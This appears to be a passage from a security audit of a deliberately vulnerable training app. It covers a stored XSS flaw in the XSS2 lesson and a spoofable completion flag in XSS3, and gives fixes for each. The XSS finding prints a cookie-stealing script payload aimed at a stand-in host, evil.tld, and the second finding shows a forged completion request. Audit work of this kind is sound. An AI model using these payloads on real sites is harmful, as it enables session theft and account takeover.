- **Explanation**: The `message` value taken from `$_POST['message']` is inserted into the database (line 65 / `addMessage()` on line 111) with no validation or encoding, and later rendered verbatim into the HTML response inside an `<li>` element without any output encoding (`htmlspecialchars`, `strip_tags`, or contextual escaping). An attacker can submit a message such as `<script>document.location='https://evil.tld/?c='+document.cookie</script>` or `<img src=x onerror=...>`; because the payload is persisted in `lesson_XSS2_messages`, it executes in the browser of **every** user who loads the lesson page (persistent/stored XSS). Impact: theft of session cookies / authentication tokens, session hijacking, actions performed on behalf of the victim (e.g., forging requests to reset the lesson or other app endpoints), keylogging, defacement, and full account takeover in a real application. Note the SQL statements themselves are parameterized (line 111 uses `?`), so the injection risk is limited to the HTML output context.

_Hardening note: apply `htmlspecialchars($message['message'], ENT_QUOTES, 'UTF-8')` (or a template auto-escaping layer) when rendering, and add a `Content-Security-Policy` header._

## challenges/single/XSS3/index.php

### [MEDIUM] Lesson completion state taken directly from an unvalidated request parameter
- **File**: `challenges/single/XSS3/index.php:65`
- **CWE**: CWE-807
- **Evidence**:
```
        if (isset($_POST['success'])) {     // If the submission is correct
            $this->setCompleted(true);
        }
```
- **Explanation**: The server decides that the exercise has been solved purely on the basis of the presence of a client-supplied `success` field in the POST body. No server-side verification of the exercise result (no payload/solution check, no signed token, no session-stored state) is performed, and the handler does not verify that the request originated from the lesson flow (no anti-CSRF token either). Anyone who can reach this endpoint — the learner themselves, or an attacker via a cross-site auto-submitting form if the app is reachable cross-origin — can mark the lesson as completed by simply posting `submit=&success=1`, permanently persisting a false "completed" state through `setCompleted(true)`. This breaks the integrity/authorization decision for the lesson progress (an attacker can also forge another user's progress if the request can be made in their session), and any downstream logic that treats "completed" as proof of a validated action (badges, progress gates, scores) is trivially spoofable.
